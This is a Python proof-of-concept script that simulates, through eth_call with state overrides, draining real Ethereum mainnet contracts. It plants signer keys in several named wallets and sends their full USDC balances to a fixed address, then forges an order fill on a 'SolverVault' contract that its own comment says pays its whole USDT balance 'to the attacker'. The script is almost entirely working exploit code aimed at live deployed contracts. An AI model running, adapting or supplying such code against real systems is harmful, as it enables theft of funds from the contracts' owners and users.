import sys,json; sys.path[:0]=['.']  # q.py: keccak, encode, call and a node reader
from q import *
from eth_keys import keys
B2=26732540; b=hex(B2); M='0xca11bde05977b3631167028862be2a173976ca11'; X='0x00000000000000000000000000000000000a77ac'
U,UT='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48','0xdac17f958d2ee523a2206206994597c13d831ec7'
H=lambda x:bytes.fromhex(keccak.new(digest_bits=256,data=x).hexdigest()); W=lambda n:n.to_bytes(32,'big'); a_=lambda a:bytes.fromhex(a[2:]); pad=lambda a:bytes(12)+a_(a)
K=[keys.PrivateKey(W(0xA11CE+i)) for i in range(4)]; AD=lambda x:x.public_key.to_address()
def sg(x,h): g=x.sign_msg_hash(h); return W(g.r)+W(g.s)+bytes([g.v+27])
sel=lambda s:bytes.fromhex(k(s)[:8])
def seq(calls,final,value=0):
    """code that makes each call (a revert bubbles up) and returns one word of the final call"""
    def build(base):
        out=b''; off=base
        for i,(to,d) in enumerate(calls+[final]):
            n=len(d).to_bytes(3,'big'); last=i==len(calls)
            out+=b'\x62'+n+b'\x62'+off.to_bytes(3,'big')+b'\x5f\x39'
            out+=(b'\x60\x20' if last else b'\x5f')+b'\x5f\x62'+n+b'\x5f\x5f\x73'+a_(to)+b'\x5a\xf1'
            p=len(out)+4+1+7; out+=b'\x62'+p.to_bytes(3,'big')+b'\x57'+b'\x3d\x5f\x5f\x3e\x3d\x5f\xfd'+b'\x5b'; off+=len(d)
        return out+b'\x60\x20\x5f\xf3'
    n=len(build(0)); return '0x'+(build(n)+b''.join(d for _,d in calls+[final])).hex()
def bal(t,a): return call(t,'balanceOf(address)(uint256)',(a,),b=b)
def go(caller,calls,t,ov):
    o={caller:{'code':seq(calls,(t,sel('balanceOf(address)')+pad(X)))},**ov}
    r=R('eth_call',{'to':caller,'data':'0x00000000'},b,o); return o,r.get('result') or 'ERR '+str(r['error'].get('message'))+' '+str(r['error'].get('data'))[:10]
tr=lambda t,v:sel('transfer(address,uint256)')+encode(['address','uint256'],[X,v])
OUT={}
def ever(name,w,t,amt,plant=None):
    e=int.from_bytes(H(W(3)),'big'); mp=lambda a,s:'0x'+H(pad(a)+W(s)).hex(); d=tr(t,amt); pid=77; eh=bytes(31)+b'\x01'
    tid=H(W(1)+a_(w)+W(pid)+eh+a_(t)+W(0)+d); assert '0x'+tid.hex()=='0x'+call(w,'txHash(uint256,bytes32,address,uint256,bytes)(bytes32)',(pid,eh,t,0,d),b=b).hex()
    h=H(b'\x19Ethereum Signed Message:\n32'+tid); A=[AD(K[0]),AD(K[1])]
    st={f'0x{e+i:064x}':'0x'+pad(A[i]).hex() for i in(0,1)}; st.update({mp(a,4):'0x'+W(1).hex() for a in A}); P={plant[0]:{'stateDiff':plant[1]}} if plant else {}
    mk=lambda s:[(w,sel('submit(uint256,bytes32,address,uint256,bytes,bytes[])')+encode(['uint256','bytes32','address','uint256','bytes','bytes[]'],[pid,eh,t,0,d,s]))]
    S=[sg(K[i],h) for i in(0,1)]; r={}
    for n,s,o in(('taken',S,True),('one-short',S[:1],True),('same-twice',[S[0],S[0]],True),('not-listed',S,False)):
        r[n]=go(X,mk(s),t,{**({w:{'stateDiff':st}} if o else {}),**P})
    print(name,{n:(x[1] if x[1][:3]=='ERR' else int(x[1],16)) for n,x in r.items()},'want',amt); OUT[name]=dict(w=w,t=t,amt=amt,r=r,b0=bal(t,X))
ever('ep','0x38741a69785e84399fcf7c5ad61d572f7ecb1dab',U,bal(U,'0x38741a69785e84399fcf7c5ad61d572f7ecb1dab'))
ever('hymx','0x3d9c68e6b4c7105a6ae66c30b204a73f053bd45d',U,bal(U,'0x3d9c68e6b4c7105a6ae66c30b204a73f053bd45d'))
AO='0xb3f2f559fe40c1f1ea1e941e982d9467208e17ae'; ever('aox',AO,U,10**9,(U,{'0x'+H(pad(AO)+W(9)).hex():'0x'+W(10**9).hex()}))
# SolverVault: a fill of an order that does not exist, paid to the attacker
V='0xbd0a894e8f8919be0b9eb0f034d1db4e1ac415cf'; G='0x74200a1b7654a79e4106e8b41385804ef3ef42e6'; ST='0x75220b7600c300005038432a0000f308e0000068'
amt=bal(UT,V); ts=int(R('eth_getBlockByNumber',b,False)['result']['timestamp'],16)
T='(bytes32,bytes32,uint256,bytes32,uint256,bytes32,bytes,bytes)'
data=sel(f'fillOrderOutputs(bytes32,{T}[],uint48,bytes)')+encode(['bytes32',T+'[]','uint48','bytes'],[b'\x11'*32,[(pad('0x'+'22'*20),pad(ST),1,pad(UT),amt,pad(X),b'',b'')],ts+3000,pad(V)])
print('selector',data[:4].hex())
ds=H(encode(['bytes32','bytes32','bytes32','uint256','address'],[H(b'EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'),H(b'SolverVault'),H(b'1'),1,V]))
eth=call(V,'EXECUTE_TYPEHASH()(bytes32)',b=b); nn=2**200+7; dl=ts+3000
h=H(b'\x19\x01'+ds+H(encode(['bytes32','address','uint256','bytes32','bytes32','uint256','uint256'],[eth,ST,0,H(data),H(b''),nn,dl])))
def ex(sig): return [(V,sel('execute(address,uint256,bytes,(address,uint256)[],uint256,uint256,bytes)')+encode(['address','uint256','bytes','(address,uint256)[]','uint256','uint256','bytes'],[ST,0,data,[],nn,dl,sig]))]
st={V:{'stateDiff':{'0x'+W(0).hex():'0x'+pad(AD(K[0])).hex()}}}; r={}
for n,c,s,o in(('taken',G,sg(K[0],h),True),('not-gas-wallet',X,sg(K[0],h),True),('other-key',G,sg(K[1],h),True),('not-listed',G,sg(K[0],h),False)): r[n]=go(c,ex(s),UT,st if o else {})
print('sv',{n:(x[1] if x[1][:3]=='ERR' else int(x[1],16)) for n,x in r.items()},'want',amt); OUT['sv']=dict(w=V,t=UT,amt=amt,r=r,b0=bal(UT,X))
json.dump(OUT,open('out.json','w'))
